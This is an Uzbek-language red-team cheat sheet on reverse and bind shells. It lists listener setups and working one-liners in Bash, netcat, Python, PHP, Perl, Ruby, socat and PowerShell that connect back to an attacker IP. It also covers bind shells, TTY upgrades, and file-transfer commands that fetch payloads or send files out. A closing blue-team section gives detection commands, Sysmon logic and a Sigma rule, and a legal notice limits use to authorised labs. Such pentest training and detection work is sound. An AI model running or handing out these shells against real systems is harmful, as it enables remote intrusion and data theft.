# ⚔️ Red Team · Reverse Shell va Bind Shell — to‘liq ma'lumotnoma

> **Qisqacha:** Shell olish — post-exploitation’ning birinchi qadami. Bu yerda: reverse vs bind farqi, listener qurish, barcha tilda bir qatorli (one-liner) shell’lar, shell’ni barqaror (stable/interactive) qilish, fayl uzatish va — eng muhimi — **blue team buni qanday aniqlaydi**. Hammasi faqat o‘z laboratoriyangiz yoki ruxsat berilgan nishonda.
>
> To‘liq tafsilot pastda. Qonuniy eslatma eng tagida.

---

## 1. Reverse vs Bind — farqi

| | **Reverse shell** | **Bind shell** |
|---|---|---|
| Ulanishni kim boshlaydi | **Target** attacker’ga chiqadi | **Attacker** target’ga ulanadi |
| Listener qayerda | Attacker tomonda | Target tomonda (port ochadi) |
| Firewall | Odatda **outbound** ochiq → ishlaydi | Target’da **inbound** port ochiq bo‘lishi kerak |
| NAT ortidagi target | Qiyin (lekin outbound ishlaydi) | Juda qiyin |
| Amalda | **Ko‘proq ishlatiladi** | Kamroq (inbound ko‘pincha yopiq) |

```
REVERSE:   Target ──────connect──────►  Attacker (listener)
BIND:      Attacker ────connect──────►  Target (listener)
```

**Nega reverse ko‘p ishlatiladi:** korxona firewall’lari ichkaridan tashqariga (outbound) chiqishga ko‘pincha ruxsat beradi (ayniqsa 80/443), lekin tashqaridan ichkariga (inbound) yopiq. Shuning uchun target o‘zi "qo‘ng‘iroq qiladi".

---

## 2. Listener qurish (attacker tomonda)

### netcat
```bash
nc -lvnp 4444
# -l listen, -v verbose, -n DNS yo‘q, -p port
```

### ncat (TLS bilan, shifrlangan)
```bash
ncat -lvnp 4444 --ssl
```

### socat (barqaror, to‘liq TTY)
```bash
socat file:`tty`,raw,echo=0 TCP-LISTEN:4444
```

### Metasploit multi/handler
```bash
msfconsole -q
use exploit/multi/handler
set PAYLOAD linux/x64/shell_reverse_tcp
set LHOST 192.168.56.10
set LPORT 4444
run
```

### pwncat-cs (zamonaviy, avtomatik barqarorlashtirish)
```bash
pwncat-cs -lp 4444
```

---

## 3. Reverse shell one-liner’lar (target’da ishga tushiriladi)

> `10.10.10.10` = attacker IP, `4444` = port. O‘z lab’ingizdagi qiymatlarga almashtiring.

### Bash
```bash
bash -i >& /dev/tcp/10.10.10.10/4444 0>&1
```
```bash
# bash -c bilan
bash -c 'bash -i >& /dev/tcp/10.10.10.10/4444 0>&1'
```
```bash
# /dev/tcp yo‘q bo‘lsa — alternativ
0<&196;exec 196<>/dev/tcp/10.10.10.10/4444; sh <&196 >&196 2>&196
```

### netcat
```bash
# klassik
nc 10.10.10.10 4444 -e /bin/bash
# -e yo‘q versiyasi (OpenBSD nc)
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 10.10.10.10 4444 >/tmp/f
```

### Python
```bash
python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.10.10.10",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);import pty;pty.spawn("/bin/bash")'
```

### PHP
```php
php -r '$sock=fsockopen("10.10.10.10",4444);exec("/bin/sh -i <&3 >&3 2>&3");'
```

### Perl
```perl
perl -e 'use Socket;$i="10.10.10.10";$p=4444;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");};'
```

### Ruby
```bash
ruby -rsocket -e'f=TCPSocket.open("10.10.10.10",4444).to_i;exec sprintf("/bin/sh -i <&%d >&%d 2>&%d",f,f,f)'
```

### socat (to‘liq interaktiv TTY)
```bash
socat TCP:10.10.10.10:4444 EXEC:'bash -li',pty,stderr,setsid,sigint,sane
```

### PowerShell (Windows)
```powershell
powershell -nop -c "$c=New-Object Net.Sockets.TCPClient('10.10.10.10',4444);$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$sb=(iex $d 2>&1|Out-String);$sb2=$sb+'PS '+(pwd).Path+'> ';$sr=([Text.Encoding]::ASCII).GetBytes($sb2);$s.Write($sr,0,$sr.Length);$s.Flush()}"
```

> **Qulay vosita:** https://www.revshells.com/ — IP/port kiritasiz, barcha tilda one-liner avtomatik chiqadi (offline ham ishlaydi). Yoki `msfvenom` bilan generatsiya (03-senior bo‘limiga qarang).

---

## 4. Bind shell one-liner’lar (target port ochadi)

### netcat (target)
```bash
nc -lvnp 4444 -e /bin/bash          # target
nc TARGET_IP 4444                    # attacker ulanadi
```

### Bash bind (fifo)
```bash
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc -lvnp 4444 >/tmp/f
```

### Python bind
```bash
python3 -c 'import socket,os,pty;s=socket.socket();s.setsockopt(socket.SOL_SOCKET,socket.SO_REUSEADDR,1);s.bind(("0.0.0.0",4444));s.listen(1);c,a=s.accept();[os.dup2(c.fileno(),f) for f in (0,1,2)];pty.spawn("/bin/bash")'
```

### socat bind (TLS bilan)
```bash
# target
socat TCP-LISTEN:4444,reuseaddr,fork EXEC:/bin/bash
# attacker
socat - TCP:TARGET_IP:4444
```

---

## 5. Shell’ni barqaror va interaktiv qilish (upgrade)

Oddiy `nc` shell’da `Ctrl+C` butun shell’ni o‘ldiradi, `tab`, `history`, `nano`/`vim` ishlamaydi. Uni **to‘liq TTY**’ga ko‘taramiz:

### Python PTY usuli (eng mashhur)
```bash
# 1-qadam (target shell ichida)
python3 -c 'import pty;pty.spawn("/bin/bash")'
# yoki: python -c ... / script -qc /bin/bash /dev/null

# 2-qadam: fon rejimiga o‘tkazish
# Ctrl+Z bosing

# 3-qadam (lokal attacker terminalda)
stty raw -echo; fg
# Enter ikki marta

# 4-qadam (qaytgan shell ichida)
export TERM=xterm
stty rows 38 columns 116    # o‘z terminal o‘lchamingiz (stty size bilan biling)
```

### Natija
Endi `Ctrl+C`, `tab` to‘ldirish, `history`, `vim`, `less` — hammasi ishlaydi.

### Oson yo‘l
- **pwncat-cs** — ulanishda avtomatik to‘liq TTY beradi, fayl yuklash/yuklab olish built-in.
- **Metasploit meterpreter** — to‘liq sessiya, `shell` buyrug‘i interaktiv.

---

## 6. Fayl uzatish (post-exploit)

| Yo‘nalish | Buyruq |
|---|---|
| Attacker → Target (HTTP) | Attacker: `python3 -m http.server 80` · Target: `wget http://ATTACKER/file` yoki `curl -O ...` |
| Target → Attacker (nc) | Attacker: `nc -lvnp 9001 > out` · Target: `nc ATTACKER 9001 < file` |
| scp (SSH bo‘lsa) | `scp file user@target:/tmp/` |
| socat | `socat -u FILE:file TCP:ATTACKER:9001` |
| Base64 (kichik fayl) | Target: `base64 -w0 file` → nusxa → Attacker: `base64 -d > file` |
| Windows | `certutil -urlcache -f http://ATTACKER/f.exe f.exe` · `powershell iwr http://ATTACKER/f -o f` |

---

## 7. 🛡️ BLUE TEAM — buni qanday aniqlaysiz

Reverse/bind shell har doim **iz qoldiradi**. Himoya tomoni:

### Tarmoq darajasida
- **Outbound anomaliya**: server odatda tashqariga ulanmaydi. To‘satdan `80/443/4444`’ga chiquvchi ulanish — shubhali.
- **Nonstandart port**: 4444, 1337, 9001 kabi portlarga ulanishlar.
- **Uzoq muddatli ulanish**: beacon/shell ulanishi soatlab ochiq turadi.
- **Zeek/Suricata**: C2 va shell traffic signaturalari.

```bash
# Blue team: hostdagi shubhali ulanishlar
ss -tnp | grep -vE ':22|:443|:80'      # odatiy bo‘lmagan ulanishlar
lsof -i -nP | grep ESTABLISHED
netstat -antp                           # jarayon bilan birga
```

### Host darajasida (EDR / log)
- **Jarayon shajarasi (process tree)**: `nginx → bash → nc` yoki `w3wp.exe → powershell.exe` — web-server’dan shell chiqishi juda shubhali.
- `/dev/tcp` ishlatilishi, `bash -i`, `mkfifo` + `nc` naqshlari.
- **auditd** (Linux) / **Sysmon** (Windows) qoidalari:

```
# Sysmon (Windows) — Event ID 1 (process create):
#   ParentImage = w3wp.exe / sqlservr.exe  AND  Image = powershell.exe/cmd.exe
# → deyarli har doim buzilish belgisi
```

### Himoya choralari (prevention)
- **Egress filtering**: serverlar faqat kerakli outbound portlardan chiqsin (firewall).
- **Application allowlisting** (AppLocker/WDAC): faqat ruxsat etilgan dasturlar.
- **EDR**: shell naqshlarini real vaqtda bloklash.
- **Least privilege**: web-server `www-data` bo‘lsin, root emas.
- **Monitoring**: `nc`, `socat`, `/dev/tcp` ishlatilishiga alert.

### Sigma qoida namunasi (detection-as-code)
```yaml
title: Linux Reverse Shell via /dev/tcp
logsource:
  product: linux
  service: auditd
detection:
  selection:
    exe|endswith: '/bash'
    command|contains:
      - '/dev/tcp/'
      - 'bash -i'
  condition: selection
level: high
```

---

## 8. Mini-amaliyot (faqat o‘z lab’ingizda)

1. Kali’da `nc -lvnp 4444`, Metasploitable’da bash reverse shell ishga tushiring.
2. Shell’ni Python PTY bilan to‘liq TTY’ga ko‘taring, `vim` ochib tekshiring.
3. **Blue team roli:** target’da `ss -tnp` bilan o‘z ulanishingizni toping.
4. Sysmon/auditd o‘rnatib, shell naqshini log’da ko‘ring va Sigma qoida yozing.

---

---

## ⚖️ Qonuniy eslatma

Bu sahifadagi tool va texnikalar **faqat o‘zingizga tegishli yoki egasidan yozma ruxsat (Rules of Engagement) olingan** tizimlarda qo‘llanadi. Ruxsatsiz skanerlash, parol sinash, kirish yoki ma’lumot o‘g‘irlash — O‘zbekiston Jinoyat Kodeksi (272–278-moddalar) va xalqaro qonunlar bo‘yicha **jinoiy javobgarlik**. Professional pentest doim **scope hujjati + yozma ruxsat** bilan boshlanadi. Mashq uchun: o‘z VM laboratoriyangiz, TryHackMe, Hack The Box, VulnHub.
